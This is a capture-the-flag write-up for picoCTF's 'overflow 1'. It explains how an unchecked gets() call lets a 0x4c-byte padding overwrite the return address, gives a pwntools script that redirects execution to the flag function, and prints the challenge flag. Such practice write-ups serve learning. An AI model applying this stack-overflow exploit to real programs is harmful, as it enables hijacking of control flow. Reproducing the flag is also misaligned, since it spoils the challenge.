# Question:
You beat the first overflow challenge. Now overflow the buffer and change the return address to the flag function in this program? You can find it in /problems/overflow-1_5_c76a107db1438c97f349f6b2d98fd6f8 on the shell server. Source.
# Hints:
Take control that return address
Make sure your address is in Little Endian.
## Exploit:
In vuln() function, you can see that the gets() don't check the bound of input value so you can overwrite the return address of vuln() in ebp+4 .
The distance from buf to ebp+4 are 0x4c bytes. So the payload seems : 
``` payload  = 'a'*0x4c + flag_address ```
The flag_address is 0x80485e6 and must be written in Endian.
## Code for exploit:
``` from pwn import *
s = process("./vuln")
flag = 0x80485e6 
payload = 'a'*0x4c
payload += p32(flag)
s.sendline(payload)
s.interactive()
```
# Flag:
```
picoCTF{n0w_w3r3_ChaNg1ng_r3tURn532066483}
 ```
